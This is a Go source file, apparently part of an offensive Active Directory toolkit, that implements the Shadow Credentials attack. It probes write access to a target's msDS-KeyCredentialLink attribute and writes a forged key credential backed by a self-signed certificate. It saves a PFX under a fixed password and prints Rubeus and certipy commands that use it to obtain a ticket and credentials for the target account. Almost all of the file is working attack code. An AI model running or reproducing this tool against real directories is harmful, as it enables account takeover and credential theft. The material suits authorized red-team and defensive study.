package shadow

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/hex"
	"fmt"
	"math/big"
	"os"
	"strings"
	"time"

	"github.com/go-ldap/ldap/v3"
	"github.com/google/uuid"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	pkcs12 "software.sslmate.com/src/go-pkcs12"
)

// pfxPassword is the password used to encrypt the PFX. We use a well-known
// constant so popular consumers (Rubeus, certipy) work without ceremony.
// Operators who want a custom password can re-encrypt the PFX themselves.
const pfxPassword = "stingad"

// Check verifies if shadow credentials attack is possible against a target
func Check(targetSAM string) error {
	output.PrintHeader("Shadow Credentials - Pre-Attack Check")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find target account
	output.PrintInfo("Searching for target: %s", targetSAM)
	target, err := findTarget(ctx, targetSAM)
	if err != nil {
		output.PrintError("Target not found: %v", err)
		return err
	}

	output.PrintSuccess("Found target: %s", target.DN)

	// Check object type
	objectClasses := target.GetAttributeValues("objectClass")
	isUser := contains(objectClasses, "user")
	isComputer := contains(objectClasses, "computer")

	if !isUser && !isComputer {
		output.PrintError("Target is not a user or computer account")
		return fmt.Errorf("invalid target type")
	}

	if isComputer {
		output.PrintInfo("Target type: Computer Account")
	} else {
		output.PrintInfo("Target type: User Account")
	}

	fmt.Println()

	// Check domain functional level
	output.PrintInfo("Checking domain compatibility...")
	if err := checkDomainCompatibility(ctx); err != nil {
		output.PrintWarning("Domain compatibility check: %v", err)
		output.PrintInfo("Shadow Credentials requires Windows Server 2016+ domain")
	} else {
		output.PrintSuccess("Domain supports Key Trust authentication")
	}

	fmt.Println()

	// Check for existing shadow credentials
	output.PrintInfo("Checking for existing shadow credentials...")
	keyCredLinks := target.GetAttributeValues("msDS-KeyCredentialLink")
	if len(keyCredLinks) > 0 {
		output.PrintWarning("Target already has %d shadow credential(s)", len(keyCredLinks))
		output.PrintInfo("You can still add more or use shadow-creds-list to view them")
	} else {
		output.PrintSuccess("No existing shadow credentials found")
	}

	fmt.Println()

	// Check write permissions
	output.PrintInfo("Testing write permissions on msDS-KeyCredentialLink...")
	canWrite, err := testWritePermissions(ctx, target.DN)
	if err != nil {
		output.PrintError("Permission check failed: %v", err)
		return err
	}

	fmt.Println()

	// Final assessment
	output.PrintHeader("Assessment")

	if canWrite {
		output.PrintSuccess("✅ You have write permissions on msDS-KeyCredentialLink")
		output.PrintSuccess("✅ Shadow Credentials attack is POSSIBLE")
		fmt.Println()
		output.PrintInfo("Next steps:")
		fmt.Printf("  1. Add shadow credential: shadow-creds-add --target %s\n", targetSAM)
		fmt.Printf("  2. Authenticate with certificate using Rubeus or PKINIT\n")
		fmt.Printf("  3. Clean up: shadow-creds-remove --target %s --deviceid <guid>\n", targetSAM)
	} else {
		output.PrintError("❌ You do NOT have write permissions on msDS-KeyCredentialLink")
		output.PrintError("❌ Shadow Credentials attack is NOT possible")
		fmt.Println()
		output.PrintInfo("Required permissions:")
		fmt.Printf("  - GenericWrite on target object\n")
		fmt.Printf("  - GenericAll on target object\n")
		fmt.Printf("  - WriteProperty on msDS-KeyCredentialLink attribute\n")
	}

	return nil
}

// Add adds a shadow credential to a target account
func Add(targetSAM string, outputFile string) error {
	output.PrintHeader("Shadow Credentials - Add")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find target account
	output.PrintInfo("Searching for target: %s", targetSAM)
	target, err := findTarget(ctx, targetSAM)
	if err != nil {
		return fmt.Errorf("failed to find target: %w", err)
	}

	output.PrintSuccess("Found target: %s", target.DN)
	output.PrintVerbose("DN: %s", target.DN)

	// Generate RSA key pair
	output.PrintInfo("Generating RSA key pair (2048-bit)...")
	privateKey, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return fmt.Errorf("failed to generate key: %w", err)
	}
	output.PrintSuccess("Key pair generated")

	// Generate device ID
	deviceID := uuid.New()
	output.PrintInfo("Device ID: %s", deviceID.String())

	// Create self-signed certificate
	output.PrintInfo("Creating self-signed certificate...")
	cert, err := createCertificate(privateKey, targetSAM, deviceID)
	if err != nil {
		return fmt.Errorf("failed to create certificate: %w", err)
	}
	output.PrintSuccess("Certificate created")

	// Build KeyCredentialLink structure (proper encoding)
	output.PrintInfo("Encoding KeyCredential structure...")
	keyCredLink, err := EncodeKeyCredential(privateKey, deviceID)
	if err != nil {
		return fmt.Errorf("failed to encode KeyCredential: %w", err)
	}
	output.PrintVerbose("KeyCredential size: %d bytes", len(keyCredLink))

	// Add to msDS-KeyCredentialLink attribute
	output.PrintInfo("Writing to msDS-KeyCredentialLink...")
	if err := addKeyCredentialLink(ctx, target.DN, keyCredLink); err != nil {
		return fmt.Errorf("failed to add KeyCredentialLink: %w", err)
	}

	output.PrintSuccess("Shadow credential added successfully!")

	// Save certificate and private key as PKCS#12 (PFX) for direct use with
	// Rubeus / certipy / impacket without an openssl conversion step.
	pfxFile := outputFile
	if pfxFile == "" {
		pfxFile = fmt.Sprintf("%s_%s.pfx", targetSAM, deviceID.String()[:8])
	}

	output.PrintInfo("Saving certificate and private key (PKCS#12 / PFX)...")
	if err := savePFX(cert, privateKey, pfxFile, pfxPassword); err != nil {
		return fmt.Errorf("failed to save PFX: %w", err)
	}
	output.PrintSuccess("Saved PFX: %s (password: %s)", pfxFile, pfxPassword)

	output.PrintHeader("Next Steps")
	fmt.Printf("  Rubeus:  Rubeus.exe asktgt /user:%s /certificate:%s /password:%s /getcredentials\n",
		targetSAM, pfxFile, pfxPassword)
	fmt.Printf("  certipy: certipy auth -pfx %s -username %s -domain <domain>\n\n",
		pfxFile, targetSAM)

	output.PrintInfo("Device ID: %s (save this to remove later)", deviceID.String())

	return nil
}

// List lists existing shadow credentials for a target
func List(targetSAM string) error {
	output.PrintHeader("Shadow Credentials - List")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find target
	target, err := findTarget(ctx, targetSAM)
	if err != nil {
		return fmt.Errorf("failed to find target: %w", err)
	}

	output.PrintInfo("Target: %s", target.DN)

	// Read msDS-KeyCredentialLink
	keyCredLinks := target.GetAttributeValues("msDS-KeyCredentialLink")
	if len(keyCredLinks) == 0 {
		output.PrintWarning("No shadow credentials found")
		return nil
	}

	output.PrintSuccess("Found %d key credential(s)", len(keyCredLinks))
	fmt.Println()

	// Parse and display each credential
	for i, keyCredLinkData := range keyCredLinks {
		fmt.Printf("\n[Credential %d]\n", i+1)

		// Unwrap the DN-Binary value (B:<count>:<hex>:<dn>) to the raw blob.
		decoded, err := parseKeyCredentialLink(keyCredLinkData)
		if err != nil {
			output.PrintError("Failed to parse DN-Binary value: %v", err)
			output.PrintInfo("Raw data length: %d bytes", len(keyCredLinkData))
			continue
		}

		kc, err := DecodeKeyCredential(decoded)
		if err != nil {
			output.PrintError("Failed to parse credential: %v", err)
			output.PrintInfo("Decoded data length: %d bytes", len(decoded))
			continue
		}

		// Display the parsed credential
		fmt.Print(kc.String())
	}

	return nil
}

// Remove removes a specific shadow credential by device ID
func Remove(targetSAM string, deviceID string) error {
	output.PrintHeader("Shadow Credentials - Remove")

	if deviceID == "" {
		return fmt.Errorf("device ID is required")
	}

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find target
	target, err := findTarget(ctx, targetSAM)
	if err != nil {
		return fmt.Errorf("failed to find target: %w", err)
	}

	output.PrintInfo("Target: %s", target.DN)
	output.PrintInfo("Removing device ID: %s", deviceID)

	// Read current KeyCredentialLinks
	keyCredLinks := target.GetAttributeValues("msDS-KeyCredentialLink")
	if len(keyCredLinks) == 0 {
		output.PrintWarning("No shadow credentials found")
		return nil
	}

	// Filter out the one to remove
	var remaining []string
	found := false
	for _, keyCredLinkData := range keyCredLinks {
		// Unwrap the DN-Binary value (B:<count>:<hex>:<dn>) to the raw blob.
		decoded, err := parseKeyCredentialLink(keyCredLinkData)
		if err != nil {
			output.PrintWarning("Failed to parse, keeping it: %v", err)
			remaining = append(remaining, keyCredLinkData)
			continue
		}

		// Parse credential to check device ID
		kc, err := DecodeKeyCredential(decoded)
		if err != nil {
			output.PrintWarning("Failed to parse credential, keeping it: %v", err)
			remaining = append(remaining, keyCredLinkData)
			continue
		}

		// Check if this is the one to remove
		if kc.DeviceID.String() == deviceID {
			found = true
			output.PrintInfo("Found matching credential: %s", deviceID)
			output.PrintVerbose("Created: %s", fileTimeToTime(kc.KeyCreationTime).Format("2006-01-02 15:04:05"))
		} else {
			// Keep this one as its original DN-Binary string for re-writing.
			remaining = append(remaining, keyCredLinkData)
		}
	}

	if !found {
		return fmt.Errorf("device ID not found in KeyCredentialLink")
	}

	// Update attribute
	modReq := ldap.NewModifyRequest(target.DN, nil)
	if len(remaining) == 0 {
		// Remove entire attribute if no credentials left
		modReq.Replace("msDS-KeyCredentialLink", []string{})
	} else {
		// Replace with remaining credentials
		modReq.Replace("msDS-KeyCredentialLink", remaining)
	}

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to modify attribute: %w", err)
	}

	output.PrintSuccess("Shadow credential removed")
	return nil
}

// Clear removes all shadow credentials from a target
func Clear(targetSAM string) error {
	output.PrintHeader("Shadow Credentials - Clear")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find target
	target, err := findTarget(ctx, targetSAM)
	if err != nil {
		return fmt.Errorf("failed to find target: %w", err)
	}

	output.PrintInfo("Target: %s", target.DN)

	// Clear msDS-KeyCredentialLink
	modReq := ldap.NewModifyRequest(target.DN, nil)
	modReq.Replace("msDS-KeyCredentialLink", []string{})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to clear attribute: %w", err)
	}

	output.PrintSuccess("All shadow credentials cleared")
	return nil
}

// Helper functions

func findTarget(ctx *auth.Context, samAccountName string) (*ldap.Entry, error) {
	filter := fmt.Sprintf("(sAMAccountName=%s)", samAccountName)
	attributes := []string{"distinguishedName", "msDS-KeyCredentialLink", "objectClass"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return nil, err
	}

	if len(result.Entries) == 0 {
		return nil, fmt.Errorf("target not found: %s", samAccountName)
	}

	return result.Entries[0], nil
}

func createCertificate(privateKey *rsa.PrivateKey, commonName string, deviceID uuid.UUID) (*x509.Certificate, error) {
	// Certificate template
	template := &x509.Certificate{
		SerialNumber: big.NewInt(time.Now().Unix()),
		Subject: pkix.Name{
			CommonName: commonName,
		},
		NotBefore:             time.Now(),
		NotAfter:              time.Now().AddDate(1, 0, 0), // Valid for 1 year
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageClientAuth},
		BasicConstraintsValid: true,
	}

	// Create self-signed certificate
	certBytes, err := x509.CreateCertificate(rand.Reader, template, template, &privateKey.PublicKey, privateKey)
	if err != nil {
		return nil, err
	}

	cert, err := x509.ParseCertificate(certBytes)
	if err != nil {
		return nil, err
	}

	return cert, nil
}

// msDS-KeyCredentialLink is a DN-Binary attribute (DNWithBinary, syntax
// 2.5.5.14, OID 2.16.840.1.113556.1.4.903) — NOT an octet string. Its LDAP
// value is the string "B:<hex-char-count>:<hex>:<object-DN>". Writing base64 of
// the raw blob makes the DC reject it ("Invalid Attribute Syntax" / "Invalid DN
// Syntax"), which is the bug this replaces.
func formatKeyCredentialLink(blob []byte, targetDN string) string {
	h := strings.ToUpper(hex.EncodeToString(blob))
	return fmt.Sprintf("B:%d:%s:%s", len(h), h, targetDN)
}

// parseKeyCredentialLink extracts the binary KeyCredential blob from a DN-Binary
// value "B:<count>:<hex>:<dn>". SplitN keeps the DN intact even if it contains ':'.
func parseKeyCredentialLink(value string) ([]byte, error) {
	parts := strings.SplitN(value, ":", 4)
	if len(parts) != 4 || !strings.EqualFold(parts[0], "B") {
		return nil, fmt.Errorf("not a DN-Binary value")
	}
	blob, err := hex.DecodeString(parts[2])
	if err != nil {
		return nil, fmt.Errorf("decode hex: %w", err)
	}
	return blob, nil
}

func addKeyCredentialLink(ctx *auth.Context, targetDN string, keyCredLink []byte) error {
	value := formatKeyCredentialLink(keyCredLink, targetDN)

	modReq := ldap.NewModifyRequest(targetDN, nil)
	modReq.Add("msDS-KeyCredentialLink", []string{value})

	return ctx.Conn.Modify(modReq)
}

// savePFX encodes the certificate + private key into a PKCS#12 file readable
// by Rubeus, certipy, and openssl.
func savePFX(cert *x509.Certificate, privateKey *rsa.PrivateKey, filename, password string) error {
	pfxBytes, err := pkcs12.Modern.Encode(privateKey, cert, nil, password)
	if err != nil {
		return fmt.Errorf("encode pkcs12: %w", err)
	}
	if err := os.WriteFile(filename, pfxBytes, 0o600); err != nil {
		return fmt.Errorf("write pfx file: %w", err)
	}
	return nil
}

// checkDomainCompatibility checks if the domain supports Key Trust
func checkDomainCompatibility(ctx *auth.Context) error {
	// Query domain object for functional level
	filter := "(objectClass=domain)"
	attributes := []string{"msDS-Behavior-Version", "whenCreated"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return fmt.Errorf("failed to query domain: %w", err)
	}

	if len(result.Entries) == 0 {
		return fmt.Errorf("domain object not found")
	}

	// Check functional level
	// Windows Server 2016 = DFL 7 (0x00000007)
	dflStr := result.Entries[0].GetAttributeValue("msDS-Behavior-Version")
	if dflStr != "" {
		var dfl int
		fmt.Sscanf(dflStr, "%d", &dfl)
		if dfl >= 7 {
			output.PrintVerbose("Domain Functional Level: %d (Windows Server 2016+)", dfl)
			return nil
		}
		return fmt.Errorf("domain functional level %d is too low (need 7+)", dfl)
	}

	return fmt.Errorf("could not determine domain functional level")
}

// testWritePermissions tests if we can write to msDS-KeyCredentialLink
func testWritePermissions(ctx *auth.Context, targetDN string) (bool, error) {
	// Try to read the current value first
	filter := fmt.Sprintf("(distinguishedName=%s)", ldap.EscapeFilter(targetDN))
	attributes := []string{"msDS-KeyCredentialLink"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		output.PrintWarning("Cannot read msDS-KeyCredentialLink attribute")
		return false, nil
	}

	if len(result.Entries) == 0 {
		return false, fmt.Errorf("target not found")
	}

	// A syntactically valid DN-Binary test value. Its content isn't a real
	// KeyCredential, so a DC with the right ACL will reject it on *content*
	// (constraint/syntax) rather than *access* — that's how we tell "can write"
	// from "cannot write". (The old code base64-encoded a dummy, which always
	// failed the DN-Binary syntax check and made this report a false negative
	// even for Domain Admins.)
	testBlob := []byte(fmt.Sprintf("TEST-SHADOWCREDS-%d", time.Now().Unix()))
	testValue := formatKeyCredentialLink(testBlob, targetDN)

	// Try to add test value
	modReq := ldap.NewModifyRequest(targetDN, nil)
	modReq.Add("msDS-KeyCredentialLink", []string{testValue})

	err = ctx.Conn.Modify(modReq)
	if err != nil {
		if ldap.IsErrorWithCode(err, ldap.LDAPResultInsufficientAccessRights) {
			output.PrintVerbose("Insufficient access rights on msDS-KeyCredentialLink")
			return false, nil
		}
		// Non-access error: the ACL permitted the write attempt; the DC only
		// rejected our dummy blob's content -> we DO have write access.
		output.PrintVerbose("Write permitted (server rejected test content, not access): %v", err)
		return true, nil
	}

	output.PrintSuccess("Write permission test successful")

	// Clean up by deleting exactly the value we added. A snapshot Replace of the
	// pre-test values is racy (it would clobber anything added concurrently) and
	// — on a DC that stores arbitrary DN-Binary content like this one — fails
	// with ATT_OR_VALUE_EXISTS; a targeted Delete only removes our dummy.
	delReq := ldap.NewModifyRequest(targetDN, nil)
	delReq.Delete("msDS-KeyCredentialLink", []string{testValue})
	if err := ctx.Conn.Modify(delReq); err != nil {
		output.PrintWarning("Failed to clean up test value (remove manually): %v", err)
	}

	return true, nil
}

// contains checks if a slice contains a string
func contains(slice []string, item string) bool {
	for _, s := range slice {
		if s == item {
			return true
		}
	}
	return false
}
